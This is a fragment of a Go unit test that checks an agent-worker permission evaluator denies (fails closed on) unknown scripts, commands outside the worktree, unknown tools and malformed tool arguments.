		{"cmd_unknown_bash_script", base("run_command", map[string]any{"CommandLine": "bash /tmp/unknown.sh"})},
		{"cmd_outside_cwd", base("run_command", map[string]any{"CommandLine": "git status", "Cwd": "/tmp/other-repo"})},

		// (d) Unknown tool / empty / malformed JSON -> fail-closed
		{"unknown_tool_with_worktree_path", base("mcp_slack_post", map[string]any{"Path": filepath.Join(worktree, "main.go")})},
		{"empty_tool_name", base("", map[string]any{"Path": filepath.Join(worktree, "main.go")})},
		{"empty_args_read", base("read_file", nil)},
		{"malformed_args_json", WorkerPermissionInput{
			HomeDir:        fakeHome,
			AppDataDir:     appDataDir,
			RexBotsHome:    rexHome,
			WorktreeRoot:   worktree,
			ConversationID: sessionA,
			ToolName:       "read_file",
			ToolArgsJSON:   "{not-json",
		}},
	}

	for _, tc := range denyCases {
		t.Run("reject/"+tc.name, func(t *testing.T) {
			ok, reason := EvaluateWorkerPermissionAutoAllow(tc.in)
			if ok || reason != "" {
				t.Fatalf("expected fail-closed (false, \"\"), got ok=%v reason=%q", ok, reason)
			}
		})
	}
}

func jsonQuote(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}
